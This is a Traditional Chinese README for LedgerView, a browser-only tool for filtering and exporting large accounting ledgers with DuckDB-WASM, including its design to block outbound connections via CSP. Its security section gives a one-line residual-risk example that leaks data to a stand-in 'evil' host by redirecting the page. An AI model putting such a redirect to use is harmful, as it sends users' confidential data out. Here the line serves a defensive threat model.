<p align="center">
  <img src="public/favicon.svg" width="76" alt="LedgerView logo" />
</p>

<h1 align="center">LedgerView</h1>

<p align="center"><b><i>Accountant made their accounting tools</i></b></p>
<p align="center">在瀏覽器內檢視、篩選、匯出大量明細帳 —— 全程本機執行，不上傳任何檔案。</p>

<p align="center">
  <img src="https://img.shields.io/badge/version-0.8.0-FD5108" alt="version" />
  <a href="LICENSE"><img src="https://img.shields.io/badge/License-MIT-yellow.svg" alt="License: MIT" /></a>
  <img src="https://img.shields.io/badge/DuckDB--WASM-OLAP-FFF000?logo=duckdb&logoColor=black" alt="DuckDB-WASM" />
  <img src="https://img.shields.io/badge/React-18-61DAFB?logo=react&logoColor=black" alt="React" />
  <img src="https://img.shields.io/badge/TypeScript-5-3178C6?logo=typescript&logoColor=white" alt="TypeScript" />
  <img src="https://img.shields.io/badge/Vite-6-646CFF?logo=vite&logoColor=white" alt="Vite" />
</p>

<p align="center">
  <a href="https://ledgerview.pages.dev"><img src="https://img.shields.io/badge/▶_Live_Demo-ledgerview.pages.dev-FD5108" alt="Live Demo" /></a>
</p>

<p align="center">
  <a href="README.md">English</a> | <b>繁體中文</b>
</p>

---

**LedgerView** 是一個在瀏覽器內檢視大量明細帳的 Webapp。它把分析式資料庫（DuckDB）以
WebAssembly 跑在瀏覽器中，因此即使是數十萬至數百萬列的明細帳，篩選、排序與滾動都能保持
流暢。篩選出需要的子集後，再**一鍵複製或匯出成 Excel**，直接拿來製作工作底稿。
**所有檔案都留在你的電腦上**：不會上傳到任何伺服器，整個 app 可部署為純靜態網站。

▶ **線上試用：** https://ledgerview.pages.dev

---

## 💡 開發原因

事務所檢視客戶的明細帳時，檔案動輒數十萬至數百萬列。**Excel 常常開不了、或卡到無法操作** ——
篩選與滾動完全不可用。

三個需求催生了這個工具：

- **大量資料下的速度。** 檢視者需要流暢地篩選、排序、滾動百萬列明細帳，並能對選定數值欄即時
  看合計／平均（查帳常用）—— 不必再匯出到別的系統。
- **客戶資料絕不能外流。** 對會計師事務所而言，保密是底線。LedgerView **全程在前端執行** ——
  不上傳、無後端 —— 並更進一步**從程式層強制不對外連線**（見下方
  **🔒 資安 — 不對外連線** 段落），即使頁面遭注入也無法把資料送出。
- **一鍵產出工作底稿。** 查帳往往要把篩選後的明細留存為底稿。篩選、排序到想要的子集後，
  LedgerView 讓你**一鍵複製**（可直接貼進 Excel）或**匯出成 Excel／CSV／Parquet**；
  也能把當下的篩選與排序存成可重複取用的**快照**——省去手動框選、複製貼上的整理工夫。

這是會計師為自己的查帳流程打造的工具 —— 因此 slogan 是
*「Accountant made their accounting tools」*。

---

## 🔧 底層實現

| 層 | 技術 | 角色 |
|---|---|---|
| 查詢引擎 | [DuckDB-WASM](https://github.com/duckdb/duckdb-wasm) | 瀏覽器內的 OLAP 資料庫；CSV 具現化、Parquet 就地串流查詢。 |
| 持久化 | OPFS（Origin Private File System） | `opfs://` 資料庫檔；不支援時自動降級為記憶體模式。 |
| 表格 | [AG Grid Community](https://www.ag-grid.com/)（MIT） | Infinite Row Model：滾動／排序／篩選轉譯為 DuckDB SQL。 |
| Excel 解析 | [SheetJS](https://sheetjs.com/) | 在 Web Worker 解析 XLSX/XLS，轉 Arrow IPC 後匯入 DuckDB。 |
| 前端 | React + Vite + TypeScript | 純靜態打包。 |

### 各格式處理方式與大小上限

| 格式 | 處理方式 | 建議上限 | 持久化 |
|---|---|---|---|
| **CSV**（UTF-8） | `CREATE TABLE AS read_csv`（具現化） | 1 GB | ✅ 保存進度 |
| **XLSX / XLS** | SheetJS 在 Web Worker 解析 → 匯入 | 100 MB | ✅ 保存進度 |
| **Parquet** | `CREATE VIEW … read_parquet`（**就地查詢／串流模式**，不具現化） | 10 GB | ✅ 磁盤模式：複製進 OPFS、會保存；記憶體模式：session-only |

- 超過建議上限時會出現軟警告（可選擇繼續）。
- **非 UTF-8 CSV（如 Big5）不支援** —— 偵測到時會提示「請另存為 CSV UTF-8 再匯入」。**JSON 不支援。**

### 資料流

```
React UI + AG Grid (Infinite Row Model)
      │  getRows(sort/filter) → SQL builder（參數化、嚴格跳脫）
      ▼
DuckDB-WASM worker ── opfs://ledgerview.db（或 :memory:）
      ▲
SheetJS parse worker（XLSX/XLS → Arrow IPC 分塊）── insertArrowFromIPCStream
```

- 每個匯入的來源 = 一個 DuckDB **relation**，以分頁切換：
  - CSV/XLSX → **base table**（具現化、有 `rowid`、持久化）。
  - Parquet → **VIEW over `read_parquet`**（就地查詢、**無 `rowid`**、session-only）。
- 篩選／排序狀態經 `src/lib/sql/` 轉成 `SELECT … WHERE … ORDER BY … LIMIT … OFFSET …`。
  欄名只取自 `DESCRIBE` 並嚴格引用，所有篩選值皆經白名單跳脫，杜絕 SQL 注入。
- 快照為 `CREATE TABLE snap_… AS SELECT …` —— **一律具現化成 base table 並存於 OPFS**
  （即使來源是 Parquet 串流 VIEW，快照也會保存，這是 session-only Parquet 的持久化出口）。

### 🔒 資安 — 不對外連線

除了「程式碼本身不連外」，本專案更**從程式層封鎖對外連線**，即使遭注入（XSS／供應鏈污染）
也無法把資料送出：

- **CSP 雙層落點：** `public/_headers` 的 HTTP header（主，含 `frame-ancestors`）＋
  `index.html` 的 `<meta http-equiv="Content-Security-Policy">`（備援）。
- 核心是 **`connect-src 'self' blob: data:`** —— 只允許同源與本地 blob/data，**不含任何外部
  來源** → `fetch`／XHR／WebSocket／`sendBeacon` 無法連外；`img-src`／`font-src`／`style-src`
  （皆無外部）再擋掉以 `<img>`、外部字型、外部 CSS `@import` 夾帶資料外送的管道。
- 執行期請求皆為**同源**（自架的 `duckdb *.wasm.gz` 與自架 Parquet 擴充）。無任何 CDN／分析／
  遙測，DuckDB 的 auto-install／auto-load 已關閉。
- **殘餘風險（已知）：** CSP 無法阻止頂層導頁（`window.location = 'https://evil/?leak=…'`）。
  要連此封死，需在瀏覽器／環境層補強（如 Chrome `URLBlocklist`／`URLAllowlist`）或離線
  （air-gap）部署 —— 本工具可完全離線運作。

### 📦 部署與打包

- `dist/` 為純靜態檔，可放任何靜態主機。使用非 COI 的 DuckDB bundle，**不需** COOP/COEP header；
  需在 **secure context**（HTTPS 或 localhost）下執行，OPFS 才可用。
- **DuckDB wasm 與 Cloudflare Pages 的 25 MiB 限制：** DuckDB 的 wasm（約 33–38 MiB）超過上限，
  故 build 時**將 wasm gzip 壓縮**（`scripts/prepare-duckdb-wasm.mjs` → `public/duckdb/*.wasm.gz`，
  約 7–9 MiB），執行期由 `src/lib/duckdb/db.ts` 的 `gunzipToWasmBlobUrl()` 解壓（以 `maybeGunzip`
  magic bytes 判斷，讓會透明解壓的 dev server 也能共用同一路徑）。
- **自架 Parquet 擴充：** 本專案自架 DuckDB Parquet 擴充（`scripts/prepare-duckdb-extensions.mjs`）
  並把 `custom_extension_repository` 指向同源 —— 因此 Parquet 可在完全離線／內網開啟、全程不對外連線。

---

## 📊 實測結果

<p align="center">
  <img src="docs/demo-9gb-parquet.gif" alt="LedgerView 滾動與篩選 8 億列、9 GB 的 Parquet 檔" />
</p>

**實測可開啟 9 GB、8 億列（800,000,000 列，共 8 欄）的 Parquet 檔，並能順暢滾動與篩選** ——
全程在瀏覽器內、以磁盤模式（OPFS 上的就地串流查詢）執行，無需任何伺服器。

| 情境 | 格式 | 列數 | 檔案大小 | 欄數 | 結果 |
|---|---|---|---|---|---|
| 大型明細帳 | Parquet | 800,000,000 | 9 GB | 8 | 順暢滾動與篩選（就地串流查詢） |

---

## 🗂️ 程式架構

```
src/
├─ components/        依區塊分的 UI
│  ├─ layout/         AppShell（工具列、分頁、狀態列、語言切換）
│  ├─ grid/           AG Grid 包裝、欄定義、datasource、filters/、儲存格選單
│  ├─ snapshots/      快照側面板
│  ├─ import/         XLSX 匯入精靈
│  └─ common/         Toasts、活動覆蓋層、Changelog 對話框、圖示
├─ store/             Zustand stores（datasets、snapshots、ui）
├─ hooks/             useImportManager（匯入佇列與精靈協調）
├─ lib/
│  ├─ duckdb/         DB 初始化、查詢佇列、activity、schema
│  ├─ sql/            SQL builder：filter-model、sort-model、ident/literal 跳脫
│  ├─ importers/      detect、csv、parquet、orchestrator + xlsx/（Web Worker）
│  ├─ exporters/      剪貼簿、xlsx、duckdb COPY（csv/parquet）、zip、download
│  ├─ opfs/           OPFS 檔案與配額
│  ├─ snapshots/      快照 建立／列出／刪除 service
│  ├─ datasets/       資料集 登錄／還原 service
│  └─ ui/             確定性任務進度
├─ i18n/              英文 + 繁體中文語系、執行期切換
└─ types/             dataset／filters／snapshot 型別
```

- **Relation 模型：** CSV/XLSX 為 base table（具現化、持久化）；Parquet 為串流 VIEW
  （session-only）。快照一律具現化成 OPFS 的 base table。
- **超大 Parquet：** 瀏覽器內 DuckDB 為 32 位元（4GB 上限）。row group 很大的檔案，請先在桌面端
  切小：`npm run repartition -- <input.parquet> [outDir] --rows-per-group 100000 --file-size 512MB`，
  再開那些小檔。
- 詳細的架構決策與理由：[`docs/DECISIONS.md`](docs/DECISIONS.md)。

---

## ⚠️ 已知限制

- **目標瀏覽器為 Chrome／Edge。** OPFS 持久化在 Firefox／Safari 支援不完整，會自動降級為
  「記憶體模式（不保存進度）」徽章，資料於關閉分頁後消失。
- **OPFS 為單一寫入者：** 同時開啟第二個 LedgerView 分頁會無法取得鎖，該分頁降級為記憶體模式。
- **記憶體上限：** WASM 為 32 位元（線性記憶體上限 4GB）。CSV 走具現化（實務建議 ≤ 1GB）；Parquet
  走就地查詢可開遠大於記憶體的檔（建議 ≤ 10GB），但**單次查詢**（大排序、高基數 DISTINCT）仍受
  4GB 限制。匯出與複製有大小防護門檻，超過時引導改用下載。
- **CSV 僅支援 UTF-8**（非 UTF-8 如 Big5 會被擋下並提示另存）；**JSON 不支援。**
- **SheetJS 版本：** 建置環境封鎖了 SheetJS 官方 CDN，因此改用 npm 上最後發布的 `xlsx@0.18.5`。
  它仍支援 XLSX/XLS 讀取與 dense 模式，但缺少之後在 CDN 版修補的安全性更新。解析在隔離的 Web
  Worker 中對使用者自有檔案進行，風險受限；若部署環境可連 `cdn.sheetjs.com`，建議改裝
  `npm i https://cdn.sheetjs.com/xlsx-0.20.3/xlsx-0.20.3.tgz`。

---

## 📄 免責聲明

本軟體按「**現狀（as-is）**」提供，不附任何明示或默示的擔保。使用者須自行負責驗證結果（資料
正確性、匯出內容、瀏覽器相容性等）。**Use at your own risk（風險自負）。**

---

<p align="center">
  <sub>LedgerView v0.8.0 · <a href="LICENSE">MIT License</a></sub>
</p>
